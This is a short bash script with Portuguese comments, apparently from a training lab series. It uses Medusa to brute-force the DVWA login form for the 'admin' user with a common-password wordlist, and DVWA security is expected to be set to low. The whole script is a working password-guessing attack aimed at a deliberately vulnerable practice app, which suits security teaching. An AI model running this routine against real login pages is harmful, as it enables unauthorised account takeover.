#!/usr/bin/env bash
# =====================================================================
# 02-brute-dvwa.sh  -  Forca bruta no formulario de login do DVWA
# Uso: ./02-brute-dvwa.sh <IP_ALVO>
# Pre-requisito: DVWA Security = low. Ajuste o caminho do FORM se preciso.
# =====================================================================
set -euo pipefail
ALVO="${1:?Informe o IP do alvo. Ex.: ./02-brute-dvwa.sh 192.168.56.20}"
WL="$(dirname "$0")/../wordlists"

medusa -h "$ALVO" \
       -u admin \
       -P "$WL/senhas-comuns.txt" \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m FORM-DATA:"username=&USER&&password=&PASS&&Login=Login" \
       -m DENY-SIGNAL:"Login failed" \
       -t 2 -v 4
